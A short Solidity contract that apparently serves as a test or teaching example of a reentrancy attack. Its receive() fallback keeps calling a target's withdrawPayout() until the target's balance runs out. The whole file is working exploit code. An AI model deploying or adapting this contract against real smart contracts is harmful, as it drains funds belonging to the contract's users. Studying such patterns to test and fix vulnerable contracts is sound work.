// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IWithdraw {
    function withdrawPayout() external;
}

/// @dev Re-enters withdrawPayout() while the target still has funds.
contract ReentrancyAttacker {
    IWithdraw public immutable target;

    constructor(address _target) {
        target = IWithdraw(_target);
    }

    function attack() external {
        target.withdrawPayout();
    }

    receive() external payable {
        if (address(target).balance >= msg.value) {
            target.withdrawPayout();
        }
    }
}
